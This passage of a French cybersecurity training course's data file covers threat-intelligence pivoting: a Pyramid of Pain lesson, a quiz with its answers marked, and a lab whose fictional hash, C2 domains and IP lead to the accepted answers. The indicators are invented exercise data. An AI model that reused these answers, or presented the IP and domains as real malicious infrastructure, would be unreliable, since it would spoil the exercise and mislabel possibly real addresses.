      'Pivot CTI remarquable. Vous avez cartographié toute l’infrastructure de commande et produit des indicateurs exploitables par l’équipe Detection Engineering.',
    passScorePercent: 75,
    sections: [
      {
        id: 'sec-11-pyramid',
        title: 'La Pyramide de la Douleur (David Bianco)',
        summary:
          'Tous les indicateurs ne se valent pas : plus vous montez dans la pyramide, plus il devient coûteux pour l’attaquant de modifier son mode opératoire.',
        keyPoints: [
          'Base (facile à changer) : Hashs → Adresses IP → Noms de domaine.',
          'Milieu : Artefacts réseau/hôte et Outils.',
          'Sommet (coût maximal pour l’adversaire) : TTPs (Tactiques, Techniques et Procédures).'
        ],
        mentorWarning:
          'Ne concluez jamais à une attribution géopolitique sans preuves techniques convergentes : restez sur les faits, les IOC et les TTPs.'
      }
    ],
    theoryQuiz: [
      {
        id: 'q-m11-1',
        prompt: 'Quel niveau se situe au sommet de la Pyramide de la Douleur (le plus coûteux à changer pour l’attaquant) ?',
        options: ['Les TTPs', 'Les hashs MD5/SHA256', 'Les adresses IP', 'Les noms de domaine'],
        correctIndex: 0,
        explanation: 'Changer de TTPs oblige l’adversaire à réécrire ses playbooks, son outillage et sa méthode.'
      },
      {
        id: 'q-m11-2',
        prompt: 'Qu’est-ce que le "pivoting" en Threat Intelligence ?',
        options: [
          'Partir d’un premier IOC (hash, IP, certificat) pour découvrir d’autres éléments liés de l’infrastructure attaquante',
          'Redémarrer un pare-feu',
          'Changer le format de date d’un SIEM',
          'Supprimer les logs anciens'
        ],
        correctIndex: 0,
        explanation: 'Le pivoting relie un artefact initial à des domaines, serveurs C2 et campagnes associées.'
      },
      {
        id: 'q-m11-3',
        prompt: 'Quel format standard facilite le partage structuré d’indicateurs CTI entre CERT et SOC ?',
        options: ['STIX / TAXII', 'JPEG', 'MP3', 'CSV non typé'],
        correctIndex: 0,
        explanation: 'STIX décrit la menace de façon structurée et TAXII assure son transport automatisé.'
      }
    ],
    lab: {
      type: 'threat_intel',
      caseId: 'CTI-2026-089',
      initialIndicator: '9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d',
      scenarioBrief:
        'Un binaire suspect a été mis en quarantaine sur un serveur DMZ. Partez de son hash initial, pivotez sur le domaine C2 puis l’IP hébergeant le panneau de contrôle afin d’identifier la famille malware et le domaine secondaire.',
      objectives: [
        'Enrichir le hash initial pour obtenir le premier domaine C2',
        'Pivoter sur le domaine puis l’IP associée pour trouver le domaine C2 de secours',
        'Renseigner la famille malware et l’infrastructure complète'
      ],
      artifacts: {
        '9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d': {
          indicator: '9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d',
          kind: 'hash',
          verdict: 'MALVEILLANT',
          sourceSummary: '54/70 détections — Famille : CobaltDropper / ShadowLoader',
          details: [
            { label: 'Famille Malware', value: 'ShadowLoader' },
            { label: 'C2 configuré', value: 'telemetry-sync-eu.net' },
            { label: 'Technique MITRE', value: 'T1071.001 (Web Protocols)' }
          ],
          pivots: ['telemetry-sync-eu.net']
        },
        'telemetry-sync-eu.net': {
          indicator: 'telemetry-sync-eu.net',
          kind: 'domain',
          verdict: 'MALVEILLANT',
          sourceSummary: 'Domaine enregistré il y a 4 jours — Résolution Passive DNS vers 193.29.13.90',
          details: [
            { label: 'Registrar', value: 'OffshoreReg Ltd' },
            { label: 'Résolution A', value: '193.29.13.90' },
            { label: 'Certificat TLS CN', value: 'cdn-edge-99.org' }
          ],
          pivots: ['193.29.13.90']
        },
        '193.29.13.90': {
          indicator: '193.29.13.90',
          kind: 'ip',
          verdict: 'MALVEILLANT',
          sourceSummary: 'VPS Bulletproof AS209999 — Héberge 2 domaines C2 actifs sur port 8443',
          details: [
            { label: 'ASN', value: 'AS209999 (Bulletproof Hosting)' },
            { label: 'Port C2 actif', value: '8443/TCP' },
            { label: 'Domaine secondaire co-hébergé', value: 'backup-api-telemetry.org' }
          ],
          pivots: ['backup-api-telemetry.org']
        },
        'backup-api-telemetry.org': {
          indicator: 'backup-api-telemetry.org',
          kind: 'domain',
          verdict: 'MALVEILLANT',
          sourceSummary: 'Domaine de secours (Fallback C2) partageant le même certificat TLS et la même IP',
          details: [
            { label: 'Rôle', value: 'Fallback C2 ShadowLoader' },
            { label: 'Action recommandée', value: 'Blocage DNS RPZ + détection SIEM rétroactive 30j' }
          ],
          pivots: []
        }
      },
      questions: [
        {
          id: 'l11-family',
          label: 'Nom de la famille malware identifiée',
          placeholder: 'ex: ShadowLoader',
          acceptedAnswers: ['ShadowLoader'],
          hint: 'Consultez la fiche du hash initial.'
        },
        {
          id: 'l11-ip',
          label: 'Adresse IP du serveur VPS hébergeant le C2',
          placeholder: 'ex: 193.29.13.90',
          acceptedAnswers: ['193.29.13.90'],
          hint: 'Pivotez sur telemetry-sync-eu.net.'
        },
        {
          id: 'l11-fallback',
          label: 'Domaine C2 secondaire découvert via l’IP',
          placeholder: 'ex: backup-api-telemetry.org',
          acceptedAnswers: ['backup-api-telemetry.org', 'backup-api-telemetry[.]org'],
          hint: 'Pivotez depuis 193.29.13.90.'
        }
      ]
    }
  }
];
